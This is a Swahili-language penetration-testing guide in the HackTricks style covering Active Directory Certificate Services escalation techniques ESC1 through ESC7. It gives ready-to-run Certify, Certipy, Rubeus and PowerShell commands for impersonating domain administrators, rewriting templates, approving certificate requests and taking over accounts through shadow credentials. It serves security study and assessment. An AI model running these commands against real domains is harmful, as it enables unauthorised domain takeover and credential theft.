# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Kupandisha Haki katika Kikoa cha AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Huu ni muhtasari wa sehemu zinazohusu mbinu za kupandisha haki katika machapisho haya:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Violezo vya Vyeti Vilivyosanidiwa Vibaya - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Maelezo

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Ufafanuzi wa Violezo vya Vyeti Vilivyosanidiwa Vibaya - ESC1

- **Enterprise CA huwapa watumiaji wenye haki chache haki za kujisajili.**
- **Idhini ya msimamizi haihitajiki.**
- **Sahihi za watu walioidhinishwa hazihitajiki.**
- **Vifafanuzi vya usalama kwenye violezo vya vyeti vinaruhusu ufikiaji mpana kupita kiasi, hivyo kuwawezesha watumiaji wenye haki chache kupata haki za kujisajili.**
- **Violezo vya vyeti vimesanidiwa kubainisha EKU zinazowezesha uthibitishaji wa utambulisho:**
  - Vitambulishi vya Extended Key Usage (EKU) kama vile Client Authentication (OID 1.3.6.1.5.5.7.3.2), PKINIT Client Authentication (1.3.6.1.5.2.3.4), Smart Card Logon (OID 1.3.6.1.4.1.311.20.2.2), Any Purpose (OID 2.5.29.37.0), au kutokuwepo kwa EKU (SubCA) vimejumuishwa.
- **Kiolezo huruhusu wanaoomba vyeti kujumuisha subjectAltName katika Certificate Signing Request (CSR):**
  - Active Directory (AD) huipa kipaumbele subjectAltName (SAN) iliyomo kwenye cheti wakati wa kuthibitisha utambulisho. Hii inamaanisha kuwa kwa kubainisha SAN katika CSR, mtu anaweza kuomba cheti ili kujifanya mtumiaji yeyote (kwa mfano, msimamizi wa kikoa). Uwezo wa mwombaji kubainisha SAN huonyeshwa katika object ya AD ya kiolezo cha cheti kupitia sifa ya `mspki-certificate-name-flag`. Sifa hii ni bitmask, na uwepo wa flag ya `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` humruhusu mwombaji kubainisha SAN.

> [!CAUTION]
> Mipangilio hii inaonyesha template inayoweza kuwa na udhaifu wa ESC1, si njia iliyokamilika ya kujifanya mtu mwingine. Hakikisha kwamba principal lengwa inaweza kujiandikisha kwenye CA inayochapisha template hiyo, kwamba CA inaruhusu uandikishaji, na kwamba cheti kinachotolewa kinatimiza kanuni za ulinganishaji thabiti wa SID za sehemu ya uthibitishaji. KDC za sasa zilizorekebishwa zinaweza kukataa UPN iliyoombwa ikiwa SID ya cheti hailingani na mlengwa; angalia [mwongozo wa Microsoft kuhusu ulinganishaji wa vyeti](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Haki za uandikishaji zilizopewa **Domain Computers** zinaweza kufanya utambulisho wa kompyuta uliotayarishwa ustahiki hata kama mtumiaji wa awali hawezi kujiandikisha. Tathmini haki za principal ya kompyuta kivyake. Angalia `msPKI-Minimal-Key-Size` kabla ya kutuma ombi: template inayohitaji funguo za RSA za biti 4096 hukataa chaguo-msingi la mteja la biti 2048. SID lengwa iliyowekwa kwenye ombi inaweza kushughulikia kutolingana kwa SID tu ikiwa CA na KDC zinakubali cheti kinachotokana na ombi hilo na ulinganishaji wake; si alama za template wala Enroll ACE pekee zinazothibitisha hilo.

Kipengele hiki wakati mwingine huwashwa ili kusaidia bidhaa au huduma za usambazaji kutengeneza vyeti vya HTTPS au vya host papo hapo, au kwa sababu ya uelewa mdogo.

Ikumbukwe kwamba kuunda cheti kwa chaguo hili husababisha onyo, jambo ambalo halitokei wakati template ya cheti iliyopo (kama vile template ya `WebServer`, ambayo imewasha `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`) inanakiliwa na kisha kubadilishwa ili kujumuisha OID ya uthibitishaji.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Matumizi mabaya

Ili **kupata template za vyeti zilizo na udhaifu** unaweza kuendesha:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Ili **kutumia vibaya udhaifu huu na kujifanya msimamizi**, mtu anaweza kuendesha:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Kisha unaweza kubadilisha **cheti kilichozalishwa kuwa katika muundo wa `.pfx`** na kukitumia **kujithibitisha kwa kutumia Rubeus au certipy** tena:<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

Faili za binary za Windows "Certreq.exe" na "Certutil.exe" zinaweza kutumika kutengeneza PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

Uorodheshaji wa templeti za vyeti ndani ya schema ya usanidi ya AD Forest, hasa zile zisizohitaji idhini au sahihi, zenye EKU ya Client Authentication au Smart Card Logon, na ambazo alama ya `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` imewashwa, unaweza kufanywa kwa kutekeleza hoja ifuatayo ya LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Violezo vya Cheti Vilivyosanidiwa Vibaya - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Maelezo

Hali ya pili ya matumizi mabaya ni tofauti ya hali ya kwanza:

1. Enterprise CA inawapa watumiaji wenye haki chache haki za kujiandikisha.
2. Sharti la kupata idhini ya msimamizi limezimwa.
3. Sharti la sahihi zilizoidhinishwa limeondolewa.
4. Maelezo ya usalama yanayoruhusu kupita kiasi kwenye kiolezo cha cheti yanawapa watumiaji wenye haki chache haki za kujiandikisha kupata vyeti.
5. **Kiolezo cha cheti kimefafanuliwa kujumuisha Any Purpose EKU au kutokuwa na EKU.**

**Any Purpose EKU** humruhusu mshambuliaji kupata cheti kwa **madhumuni yoyote**, ikiwa ni pamoja na uthibitishaji wa mteja, uthibitishaji wa seva, kutia sahihi msimbo, n.k. **Mbinu ileile iliyotumika kwa ESC3** inaweza kutumiwa kutumia vibaya hali hii.

Vyeti **visivyo na EKU**, ambavyo hufanya kazi kama vyeti vya CA ya ngazi ya chini, vinaweza kutumiwa vibaya kwa **madhumuni yoyote** na **vinaweza pia kutumiwa kutia sahihi vyeti vipya**. Hivyo, mshambuliaji anaweza kubainisha EKU au sehemu zozote katika vyeti vipya kwa kutumia cheti cha CA ya ngazi ya chini.

Hata hivyo, vyeti vipya vilivyoundwa kwa ajili ya **uthibitishaji wa kikoa** havitafanya kazi ikiwa CA ya ngazi ya chini haiaminiwi na kitu cha **`NTAuthCertificates`**, ambalo ndilo chaguo-msingi. Hata hivyo, mshambuliaji bado anaweza kuunda **vyeti vipya vyenye EKU yoyote** na thamani zozote za cheti. Vyeti hivyo vinaweza **kutumiwa vibaya** kwa madhumuni mengi (kwa mfano, kutia sahihi msimbo, uthibitishaji wa seva, n.k.) na vinaweza kuwa na athari kubwa kwa programu nyingine kwenye mtandao kama SAML, AD FS, au IPSec.<sup>[[6]](#references)</sup>

Ili kuorodhesha violezo vinavyolingana na hali hii ndani ya skima ya usanidi ya AD Forest, hoja ifuatayo ya LDAP inaweza kuendeshwa:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Violezo vya Wakala wa Usajili Vilivyosanidiwa Vibaya - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Maelezo

Hali hii inafanana na hali ya kwanza na ya pili, lakini **inatumia vibaya** **EKU tofauti** (Certificate Request Agent) na **violezo 2 tofauti** (kwa hiyo ina makundi 2 ya masharti),

**Certificate Request Agent EKU** (OID 1.3.6.1.4.1.311.20.2.1), inayojulikana kama **Enrollment Agent** katika nyaraka za Microsoft, humruhusu mhusika **kujiandikisha** ili kupata **cheti** **kwa niaba ya mtumiaji mwingine**.

**“Enrollment agent”** hujiandikisha kupitia **kiolezo** hicho na kutumia **cheti kinachopatikana kutia saini ya pamoja kwenye CSR kwa niaba ya mtumiaji mwingine**. Kisha **hutuma** **CSR iliyotiwa saini ya pamoja** kwa CA, akijiandikisha kupitia **kiolezo** kinachoruhusu **“kujiandikisha kwa niaba ya mwingine”**, na CA hujibu kwa **cheti kinachomilikiwa na mtumiaji “mwingine”**.<sup>[[6]](#references)</sup>

**Masharti ya 1:**

- Enterprise CA huwapa watumiaji wenye mapendeleo ya chini haki za kujiandikisha.
- Sharti la kupata idhini ya msimamizi limeondolewa.
- Hakuna sharti la saini zilizoidhinishwa.
- Kifafanuzi cha usalama cha kiolezo cha cheti kinaruhusu mengi kupita kiasi, na kuwapa watumiaji wenye mapendeleo ya chini haki za kujiandikisha.
- Kiolezo cha cheti kinajumuisha Certificate Request Agent EKU, na kuwezesha kuomba violezo vingine vya vyeti kwa niaba ya wahusika wengine.

**Masharti ya 2:**

- Enterprise CA huwapa watumiaji wenye mapendeleo ya chini haki za kujiandikisha.
- Idhini ya msimamizi inapitiwa.
- Kiolezo lengwa cha toleo la 1 kinaweza kukubali enrollment agent bila vidhibiti vipya vya kina vya sera ya utoaji; kwa toleo la 2 au jipya zaidi, tathmini masharti yake ya utoaji yanayohusu sera ya programu na saini zilizoidhinishwa badala ya kukiondoa kiolezo kwa kutegemea toleo pekee.
- EKU iliyofafanuliwa katika kiolezo cha cheti inaruhusu uthibitishaji wa utambulisho kwenye domain.
- Vizuizi kwa enrollment agents havijatumika kwenye CA.

Kiolezo lengwa lazima pia kiwe kimechapishwa na CA iliyochaguliwa, kiruhusu akaunti lengwa kujiandikisha, na kiunge mkono matumizi yaliyokusudiwa ya uthibitishaji wa utambulisho kwenye domain. Angalia sifa za subject/SAN zinazohitajika kwenye akaunti hiyo; kwa mfano, kiolezo kinachounda anwani ya barua pepe ya subject kutoka AD hakiwezi kutoa cheti kwa akaunti isiyo na thamani ya `mail` inayohitajika. Cheti cha wakala pekee hakitoshelezi masharti haya ya kiolezo lengwa.

### <span class="translation-source-anchor" id="abuse-1"></span>Matumizi Mabaya

Unaweza kutumia [**Certify**](https://github.com/GhostPack/Certify) au [**Certipy**](https://github.com/ly4k/Certipy) kutumia vibaya hali hii:<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

**Watumiaji** wanaoruhusiwa **kupata** **cheti cha wakala wa uandikishaji**, violezo ambavyo **mawakala** wa uandikishaji wanaruhusiwa kujiandikisha navyo, na **akaunti** ambazo wakala wa uandikishaji anaweza kuzifanyia kazi zinaweza kuwekewa vikwazo na enterprise CAs. Hili hufanywa kwa kufungua **snap-in** ya `certsrc.msc`, **kubofya CA kwa kitufe cha kulia**, **kubofya Properties**, kisha **kwenda** kwenye kichupo cha “Enrollment Agents”.

Hata hivyo, imebainika kuwa mpangilio wa **chaguo-msingi** wa CAs ni “**Do not restrict enrollment agents**.” Wasimamizi wanapoweka kizuizi kwa mawakala wa uandikishaji kwa kuchagua “Restrict enrollment agents,” usanidi wa chaguo-msingi bado unaruhusu mambo mengi kupita kiasi. Unampa **Everyone** ruhusa ya kujiandikisha katika violezo vyote kwa niaba ya mtu yeyote.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC za PowerShell za Windows pekee kwa kutumia Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) hutekeleza ESC1 na ESC2/ESC3 bila Certify au Certipy. Skripti zake huunda ufunguo wa RSA wa biti 2048 unaoweza kuhamishwa kwa kutumia COM API ya `X509Enrollment`, huunda ombi la PKCS#10, hutafuta `pKIEnrollmentService` ya kwanza kupitia LDAP, huwasilisha ombi hilo kupitia `CertificateAuthority.Request`, husakinisha jibu katika `Cert:\CurrentUser\My`, na huhamisha PFX iliyosimbwa kwa Base64. Skripti ya ESC1 huongeza UPN SAN iliyochaguliwa na mshambuliaji (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, thamani `0xb`), ilhali skripti za ESC2/ESC3 hutumia cheti cha kwanza kutia saini ombi la PKCS#7 la kutenda kwa niaba ya mwingine.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Skripti huchapisha Base64 ya **PFX**, ambayo inajumuisha ufunguo wa faragha, kwa matumizi ya moja kwa moja na Rubeus. Usiibadilishe na `[Convert]::ToBase64String($cert.RawData)`: `RawData` husimba cheti cha umma pekee na haiwezi kutia saini ombi la PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Udhibiti wa Ufikiaji wa Template ya Cheti Yenye Udhaifu - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Maelezo**

**Kifafanuzi cha usalama** kwenye **template za vyeti** kinafafanua **ruhusa** ambazo **wahusika wa AD** mahususi wanazo kuhusiana na template.

Iwapo **mshambuliaji** ana **ruhusa** zinazohitajika za **kubadilisha** **template** na **kuanzisha** **mipangilio isiyo sahihi inayoweza kutumiwa vibaya** iliyoelezwa katika **sehemu zilizotangulia**, kupandisha mamlaka kunaweza kuwezeshwa.

Ruhusa muhimu zinazotumika kwa template za vyeti ni pamoja na:<sup>[[6]](#references)</sup>

- **Owner:** Hutoa udhibiti wa moja kwa moja juu ya kitu, na kuruhusu kubadilisha sifa zozote.
- **FullControl:** Hutoa mamlaka kamili juu ya kitu, ikijumuisha uwezo wa kubadilisha sifa zozote.
- **WriteOwner:** Huruhusu kubadilisha mmiliki wa kitu na kumweka mhusika aliye chini ya udhibiti wa mshambuliaji.
- **WriteDacl:** Huruhusu kurekebisha vidhibiti vya ufikiaji, jambo linaloweza kumpa mshambuliaji FullControl.
- **WriteProperty:** Huidhinisha kuhariri sifa zozote za kitu.

Pia kagua DACL kwenye kontena la `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. ACE husika ya `CreateChild` inayohusu [darasa la `pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), au udhibiti kamili wa jumla, inaweza kuruhusu kuunda kitu kipya cha template. [Microsoft inaeleza](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) kuwa kontena hilo linahifadhi vitu hivi vya template. Kagua ACE zinazolingana za kukataa ufikiaji na urithi wa ruhusa kabla ya kuamua ikiwa uundaji huo unawezekana. Template iliyoundwa haitoi cheti yenyewe: CA lazima iichapishe, mhusika anayeomba anahitaji ruhusa ya kusajili cheti, na cheti lazima kiweze kuhusishwa na utambulisho uliokusudiwa kwenye sehemu ya uthibitishaji wa utambulisho.

### <span class="translation-source-anchor" id="abuse-2"></span>Matumizi Mabaya

Ili kubaini wahusika walio na ruhusa za kuhariri template na vitu vingine vya PKI, orodhesha kwa kutumia Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Mfano wa kupandisha upendeleo kama ule uliotangulia:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 hutokea mtumiaji anapokuwa na ruhusa za kuandika kwenye kiolezo cha cheti. Kwa mfano, ruhusa hizo zinaweza kutumiwa vibaya kubatilisha usanidi wa kiolezo cha cheti ili kukifanya kiwe katika hatari ya ESC1.

Kiolezo ambacho tayari kinamruhusu anayejiandikisha kubainisha subject lakini kina matumizi ya Server Authentication pekee si, chenyewe tu, kiolezo cha kuingia kwa mtumiaji. Akiwa na haki zinazotumika za kudhibiti kiolezo, mshambuliaji anaweza kubadilisha EKU zake za uthibitishaji au sera za programu kabla ya kuomba cheti; [Microsoft inaeleza matumizi ya Smartcard Logon EKU kwa kuingia](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Hakikisha kuwa CA inachapisha kiolezo kilichobadilishwa, mwombaji anaweza kujiandikisha, masharti ya idhini/saini yametimizwa, na cheti kilichotolewa kinaunganishwa na akaunti iliyokusudiwa. Hasa, [domain controllers zilizosasishwa zikiwa katika Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) hukataa vyeti visivyo na strong mapping; kuongeza UPN ya mlengwa kwenye ombi hakupiti sharti hilo.

Kama tunavyoona katika njia iliyo hapo juu, ni `JOHNPC` pekee iliyo na ruhusa hizi, lakini mtumiaji wetu `JOHN` ana uhusiano mpya wa `AddKeyCredentialLink` kuelekea `JOHNPC`. Kwa kuwa mbinu hii inahusiana na vyeti, pia nimeitekeleza shambulio hili, linalojulikana kama [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Huu hapa ni mwonjo mdogo wa amri ya Certipy ya `shadow auto` ya kupata NT hash ya mhanga.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** inaweza kubadilisha usanidi wa kiolezo cha cheti kwa amri moja. Kwa **chaguo-msingi**, Certipy **itabadilisha** usanidi huo na kuufanya **uwe katika hatari ya ESC1**. Tunaweza pia kubainisha **kigezo cha `-save-old` ili kuhifadhi usanidi wa awali**, jambo ambalo litatusaidia **kurejesha** usanidi baada ya shambulio letu.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Udhibiti wa Ufikiaji wa Kitu cha PKI Wenye Udhaifu - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Maelezo

Mtandao mpana wa mahusiano yanayotegemea ACL yaliyounganishwa, unaojumuisha vitu kadhaa zaidi ya violezo vya vyeti na mamlaka ya vyeti, unaweza kuathiri usalama wa mfumo mzima wa AD CS. Vitu hivi vinavyoweza kuathiri usalama kwa kiasi kikubwa ni pamoja na:

- Kitu cha kompyuta cha AD cha seva ya CA, ambacho kinaweza kuhujumiwa kupitia mbinu kama S4U2Self au S4U2Proxy.
- Seva ya RPC/DCOM ya seva ya CA.
- Kitu chochote cha AD kilicho chini yake au kontena lolote ndani ya njia mahususi ya kontena `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Njia hii inajumuisha, bila kuishia hapo, kontena na vitu kama kontena la Certificate Templates, kontena la Certification Authorities, kitu cha NTAuthCertificates, na kontena la Enrollment Services.

Usalama wa mfumo wa PKI unaweza kuhujumiwa ikiwa mshambuliaji mwenye mapendeleo machache atafanikiwa kupata udhibiti wa kipengele chochote kati ya hivi muhimu.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Maelezo

Mada inayojadiliwa katika [**chapisho la CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) pia inagusia athari za alama ya **`EDITF_ATTRIBUTESUBJECTALTNAME2`**, kama zilivyoelezwa na Microsoft. Mpangilio huu unapowashwa kwenye Mamlaka ya Vyeti (CA), unaruhusu kujumuishwa kwa **thamani zilizobainishwa na mtumiaji** katika **jina mbadala la mhusika** kwa **ombi lolote**, yakiwemo maombi yanayoundwa kutoka Active Directory®. Kwa hiyo, mpangilio huu unamwezesha **mvamizi** kujiandikisha kupitia **kiolezo chochote** kilichowekwa kwa ajili ya **uthibitishaji** wa domain—hasa vile vinavyoruhusu watumiaji **wasio na mapendeleo** kujiandikisha, kama kiolezo cha kawaida cha User. Matokeo yake, cheti kinaweza kupatikana, na kumwezesha mvamizi kujithibitisha kama msimamizi wa domain au **huluki nyingine yoyote inayotumika** ndani ya domain.<sup>[[9]](#references)</sup>

**Angalizo**: Mbinu ya kuongeza **majina mbadala** kwenye Ombi la Kusaini Cheti (CSR), kupitia hoja ya `-attrib "SAN:"` katika `certreq.exe` (inayojulikana kama “Jozi za Jina na Thamani”), **inatofautiana** na mkakati wa kutumia vibaya SAN katika ESC1. Hapa, tofauti iko katika **jinsi taarifa za akaunti zinavyowekwa**—ndani ya sifa ya cheti, badala ya kiendelezi.

### <span class="translation-source-anchor" id="abuse-3"></span>Matumizi Mabaya

Ili kuthibitisha kama mpangilio huo umewashwa, mashirika yanaweza kutumia amri ifuatayo pamoja na `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Operesheni hii kimsingi hutumia **ufikiaji wa mbali wa sajili**, kwa hiyo, mbinu mbadala inaweza kuwa:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Zana kama [**Certify**](https://github.com/GhostPack/Certify) na [**Certipy**](https://github.com/ly4k/Certipy) zinaweza kugundua usanidi huu usio sahihi na kuutumia vibaya:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Ili kubadilisha mipangilio hii, ikizingatiwa kuwa mtu ana haki za **usimamizi wa domain** au haki zinazolingana nazo, amri ifuatayo inaweza kutekelezwa kutoka kwenye kituo chochote cha kazi:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Ili kuzima usanidi huu katika mazingira yako, unaweza kuondoa flag kwa kutumia:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Baada ya masasisho ya usalama ya Mei 2022, **vyeti** vipya vinavyotolewa vitakuwa na **kiendelezi cha usalama** kinachojumuisha **sifa ya `objectSid` ya mwombaji**. Kwa ESC1, SID hii hutokana na SAN iliyobainishwa. Hata hivyo, kwa **ESC6**, SID hulingana na **`objectSid` ya mwombaji**, si SAN.\
> Ili kutumia udhaifu wa ESC6, ni muhimu mfumo uwe katika hatari ya ESC10 (Ulinganishaji Dhaifu wa Vyeti), ambayo huipa **SAN kipaumbele kuliko kiendelezi kipya cha usalama**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Udhibiti wa Ufikiaji wa Mamlaka ya Vyeti Wenye Udhaifu - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Shambulio la 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Maelezo

Udhibiti wa ufikiaji wa mamlaka ya vyeti unasimamiwa kupitia seti ya ruhusa zinazoongoza vitendo vya CA. Ruhusa hizi zinaweza kuonekana kwa kufungua `certsrv.msc`, kubofya CA kwa kitufe cha kulia, kuchagua sifa, kisha kwenda kwenye kichupo cha Security. Zaidi ya hayo, ruhusa zinaweza kuorodheshwa kwa kutumia moduli ya PSPKI kwa amri kama hizi:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Hii inatoa ufahamu kuhusu haki kuu, yaani **`ManageCA`** na **`ManageCertificates`**, zinazolingana na majukumu ya “msimamizi wa CA” na “Msimamizi wa Vyeti” mtawalia.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Matumizi Mabaya

Kuwa na haki za **`ManageCA`** kwenye mamlaka ya vyeti humwezesha mhusika kubadilisha mipangilio kwa mbali kwa kutumia PSPKI. Hii inajumuisha kuwasha au kuzima alama ya **`EDITF_ATTRIBUTESUBJECTALTNAME2`** ili kuruhusu SAN kubainishwa katika template yoyote, jambo muhimu katika kupandisha haki ndani ya domain.

Mchakato huu unaweza kurahisishwa kwa kutumia cmdlet ya PSPKI ya **Enable-PolicyModuleFlag**, inayoruhusu mabadiliko bila kuingiliana moja kwa moja na GUI.

Kuwa na haki za **`ManageCertificates`** huruhusu kuidhinisha maombi yanayosubiri, na hivyo kukwepa kwa ufanisi ulinzi wa "uidhinishaji wa msimamizi wa vyeti wa CA".

Moduli za **Certify** na **PSPKI** zinaweza kutumiwa pamoja kuomba, kuidhinisha na kupakua cheti:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Shambulio la 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Maelezo

> [!WARNING]
> Katika **shambulio lililotangulia**, ruhusa za **`Manage CA`** zilitumika **kuwasha** bendera ya **EDITF_ATTRIBUTESUBJECTALTNAME2** ili kutekeleza **shambulio la ESC6**, lakini hili halitakuwa na athari yoyote hadi huduma ya CA (`CertSvc`) iwashwe upya. Mtumiaji akiwa na haki ya ufikiaji ya `Manage CA`, anaruhusiwa pia **kuwasha huduma upya**. Hata hivyo, hii **haimaanishi kwamba mtumiaji anaweza kuwasha huduma upya akiwa mbali**. Zaidi ya hayo, kuhusu E**SC6, huenda isifanye kazi moja kwa moja** katika mazingira mengi yaliyowekewa viraka kutokana na masasisho ya usalama ya Mei 2022.

Kwa hiyo, shambulio jingine limewasilishwa hapa.

Mahitaji ya awali:

- Ruhusa ya **`ManageCA` pekee**
- Ruhusa ya **`Manage Certificates`** (inaweza kutolewa kupitia **`ManageCA`**)
- Kiolezo cha cheti **`SubCA`** lazima kiwe **kimewashwa** (kinaweza kuwashwa kupitia **`ManageCA`**)

